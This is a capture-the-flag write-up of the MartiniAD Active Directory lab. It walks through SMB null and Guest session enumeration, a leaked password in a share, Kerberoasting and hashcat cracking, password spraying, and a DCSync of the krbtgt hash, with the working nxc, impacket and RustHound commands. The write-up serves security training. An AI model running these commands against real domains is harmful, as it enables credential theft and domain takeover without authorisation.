---
title: 'MartiniAD — null session to Domain Admin'
date: 2026-06-15
summary: 'A full Active Directory chain on the MartiniAD lab (HackSmarterLabs): null-session SMB enumeration to leaked credentials, Kerberoasting a service account, password-spraying to a Tier-0 admin, and DCSync for the krbtgt hash.'
platform: HackSmarterLabs
category: misc
difficulty: easy
tags: [active-directory, kerberoasting, smb, password-reuse]
chain:
  - { phase: 'Recon', label: 'Null session works; Guest can read and write the Notes share' }
  - { phase: 'Initial Access', label: 'notes.txt in the share leaks a domain user''s password' }
  - { phase: 'Enumeration', label: 'LDAP signing blocks binds, so a Kerberos TGT feeds RustHound' }
  - { phase: 'Credential Access', label: 'Kerberoast the service account, crack the TGS with hashcat' }
  - { phase: 'Lateral Movement', label: 'Spray both passwords across every user: athena.t0 hits' }
  - { phase: 'Domain Admin', label: 'athena.t0 is Domain Admin, so DCSync the krbtgt hash' }
---

![MartiniAD lab banner from Hack Smarter: the title over a dim cocktail bar with three martini glasses, marked FREE](./images/martiniad/Pasted-image-20260515110930.png)

> [!NOTE]
> An adult beverage company "Martini Bars" recently had a corporate breach and the compliance and risk team dictates they perform a penetration test at one of their branch offices. The Hack Smarter team has been authorized to perform an internal black box pentest.

## Information Gathering
### Retrieving the `Hostname` and Domain Name
```bash
[May 15, 2026 - 11:20:56 (IST)] exegol-neuron MartiniAD # nxc smb 10.1.44.236
SMB         10.1.44.236     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
```
- Hostname - `DC01`
- Domain - `DRY.MARTINI.BARS`
### Network Scan


### SMB Enumeration
Lets start with checking if null auth is allowed
```bash
nxc smb "$DOMAIN" -u '' -p ''
```
![nxc smb with an empty username and password authenticates to DC01 as DRY.MARTINI.BARS\ with a [+], confirming null sessions work](./images/martiniad/Pasted-image-20260515115623.png)
Yes, null auth is allowed on the domain
Now let's see if we can check the shares that the machine exposes and if we are allowed to use them.
```bash
nxc smb "$DOMAIN" -u '' -p '' --shares
```
![nxc smb share enumeration over a null session lists ADMIN$, C$, IPC$, NETLOGON, notes and SYSVOL, with no read or write permission on any of them](./images/martiniad/Pasted-image-20260515115746.png)
We cannot access any share with null auth, now let's check if the Guest account is enabled or not and if it is enabled what shares we can access with it.
```bash
nxc smb "$DOMAIN" -u 'Guest' -p '' --shares
```
![nxc smb share enumeration as Guest with a blank password: IPC$ is READ and the notes share is READ,WRITE](./images/martiniad/Pasted-image-20260515115953.png)
Guest account is enabled and we have access R&W permissions on a share called `Notes`. Let's see what is inside
![smbclientng logged in as Guest: the shares table, then use notes, ls showing a 129-byte notes.txt, and get notes.txt downloading it](./images/martiniad/Pasted-image-20260515121340.png)
Inside the share, we have a file called `notes.txt`, we have downloaded it, now let's see what it says.
![batcat notes.txt: a to-do list (order more gin, look for an engagement ring, check notes works from Linux Mint) ending in a creds line whose username and password are redacted in red](./images/martiniad/Pasted-image-20260515121949.png)
We have credentials, Now let's use them for a bloodhound dump
I am more comfortable with using `rusthound-ce` so i will be using that, you can use any tool of your choice for the dump.

### Bloodhound
#### BloodHound Collection — LDAP Signing Enforcement

##### The Problem
Initial RustHound collection with plaintext credentials over LDAP (port 389) failed immediately:
> `LDAP operation result: rc=8 (strongerAuthRequired)`
![rusthound-ce with a password bind fails: LDAP operation result rc=8 (strongerAuthRequired), the server requires integrity checking, with rc=8 boxed in red](./images/martiniad/Pasted-image-20260515125406.png)

The DC had **LDAP signing enforced**, meaning it rejects simple password-based binds unless the connection is protected by TLS or Kerberos integrity checking. Port 636 (LDAPS) appeared open in the nmap scan but returned `tcpwrapped` — the DC had no properly configured TLS certificate, so every LDAPS connection was reset before the handshake completed.
![nmap service scan of DC01 with port 636/tcp highlighted as tcpwrapped, plus open DNS, Kerberos, LDAP, SMB and RDP ports and the RDP NTLM info for DC01.DRY.MARTINI.BARS](./images/martiniad/Pasted-image-20260515125458.png)
##### The Fix
The solution is to authenticate via **`Kerberos`** rather than a password bind, which satisfies the signing requirement without needing `TLS`.

**Step 1 — Get a `TGT`:**
```bash
getTGT.py -dc-ip "$DC_HOST" "$DOMAIN"/"$USER":"$PASSWORD"
export KRB5CCNAME=/path/to/mprice.ccache
```
![getTGT.py as mprice prints the Impacket banner and saves the Kerberos ticket to mprice.ccache](./images/martiniad/Pasted-image-20260515125614.png)

**Step 2 — Run `RustHound` with `-k` flag:**
```bash
rusthound-ce -d "$DOMAIN" -k -c All -f DC01.DRY.MARTINI.BARS -i $DC_IP --dns-tcp
```
![rusthound-ce with -k connects over Kerberos, collects every naming context and writes a zip: 7 users, 63 groups, 1 computer, 2 GPOs](./images/martiniad/Pasted-image-20260515125714.png)
##### Why This Works
`Kerberos` uses mutual authentication with integrity checking built into the protocol itself. The DC's signing requirement is satisfied because `Kerberos` `SASL` binds are inherently signed — no `TLS` needed. `RustHound` correctly passes the `ccache` through for the `LDAP` bind, unlike `nxc's BloodHound` module which drops back to password auth.
##### Key Takeaway

If you hit `strongerAuthRequired` (rc=8) and LDAPS is unavailable or broken: **get a TGT first and use `-k`**. Don't waste time debugging certificates.

#### Investigating with bloodhound
![BloodHound graph for MPRICE@DRY.MARTINI.BARS: only MemberOf edges to Domain Users, Authenticated Users, Users, Everyone and Pre-Windows 2000 Compatible Access](./images/martiniad/Pasted-image-20260515130453.png)
Our current user has no special privileges, let's see if we have other account's we can access with other techniques
![BloodHound Kerberoastable users query with one result, ATHENA_SVC@DRY.MARTINI.BARS, not marked Tier Zero](./images/martiniad/Pasted-image-20260515130559.png)
No `ASREPRoastable` users but a `kerberoastable` user, looks interesting.
## Exploitation

### Kerberoasting

>**Kerberoasting** is a technique where adversaries request encrypted Kerberos service tickets (TGS) for accounts with Service Principal Names (SPNs) and crack the password hashes offline to recover plaintext credentials.  Classified under **MITRE ATT&CK ID T1558.003**, this method allows any authenticated domain user to harvest service account passwords without triggering immediate alerts, as the initial ticket requests are legitimate Kerberos operations.

To do this we can use `NetExec` or `GetUserSPNs.py` ( A part of the impacket toolkit).
#### Using `GetUserSPNs.py`
```bash
 GetUserSPNs.py -outputfile Kerberoastables.txt -dc-ip "$DC_IP" "$DOMAIN"/"$USER":"$PASSWORD"
```
![GetUserSPNs.py finds ATHENA_SVC with SPN HTTP/athena.dry.martini.bar in Remote Management Users, and cat Kerberoastables.txt shows its $krb5tgs$23$ hash](./images/martiniad/Pasted-image-20260515131427.png)

#### Using netexec
```bash
nxc ldap "$DOMAIN" -u "$USER" -p "$PASSWORD" --kerberoasting Kerberoastable.txt
```
![The nxc ldap kerberoasting option, run as mprice, returns the same $krb5tgs$23$ TGS hash for ATHENA_SVC, a member of Remote Management Users and Remote Desktop Users](./images/martiniad/Pasted-image-20260515131547.png)

### Cracking the TGS with hashcat
To find the mode we can either do a simple google search or ask an AI, or you can do matching
![hashcat -h filtered for Kerberos, with red arrows matching the $krb5tgs$23$ hash prefix to mode 13100, Kerberos 5 etype 23 TGS-REP](./images/martiniad/Pasted-image-20260515131754.png)

Cracked!!!!![hashcat mode 13100 against rockyou.txt shows Status: Cracked for the ATHENA_SVC TGS hash after about 11 seconds, with the recovered password redacted](./images/martiniad/Pasted-image-20260515131837.png)

## Post Exploitation
Now lets check what privileges does the user whose password we cracked have
![BloodHound graph for ATHENA_SVC@DRY.MARTINI.BARS showing MemberOf edges to Remote Management Users and Remote Desktop Users as well as Domain Users](./images/martiniad/Pasted-image-20260515132034.png)
We can use this user over RDP or WINRM as he is a member of both `Remote Desktop Users` and `Remote Management Users`.
Lets login via WinRM and try to elevate ourselves.

### EvilwinRM
I tried a lot of things and found nothing, then i thought about password spraying the two credentials and see if we find anything.

### Password Spray
Before we do a password spray we need a list of users that exist.
To get those users we will be using NetExec

#### Getting all the users
To get the users we will use the nxc with ldap protocol and use the flag `--users-export` to save the users to a file
```bash
nxc ldap "$DOMAIN" -u "$USER" -p "$PASSWORD" --users-export users.txt
```
![nxc ldap with the users-export option, run as ATHENA_SVC, enumerates six domain users (Administrator, Guest, krbtgt, mprice, athena.t0, ATHENA_SVC) and writes them to users.txt](./images/martiniad/Pasted-image-20260515145532.png)
Now let's spray the passwords

#### Password Spray
Make a file called passwords and store the 2 passwords we have inside it then do the spray
```bash
nxc ldap "$DOMAIN" -u users.txt -p passwords --continue-on-success
```
![nxc ldap password spray of users.txt against both passwords, with athena.t0 succeeding and flagged (admin), boxed in red](./images/martiniad/Pasted-image-20260515145911.png)
We got access to another user called `athena.t0`, most likely a Tier 0 Admin, let's check in Bloodhound
![BloodHound graph for ATHENA.T0@DRY.MARTINI.BARS with its MemberOf edge to Domain Admins boxed in red](./images/martiniad/Pasted-image-20260515150125.png)
He is a domain admin.
Now do a DCSync attack and get the KRBTGT hash and submit it to finish the machine
```bash
nxc smb "$DOMAIN" -u "$USER" -p "$PASSWORD" --ntds --user krbtgt
```
![nxc smb NTDS dump limited to krbtgt, run as athena.t0 (admin), extracts the krbtgt NTDS hash, redacted in red, and saves it to the nxc logs](./images/martiniad/Pasted-image-20260515150917.png)
![Hack Smarter lab page showing a Congratulations, course complete dialog with confetti, and the KRBTGT NT hash answer marked Correct](./images/martiniad/Pasted-image-20260515150944.png)
PWNED!!!!!!!
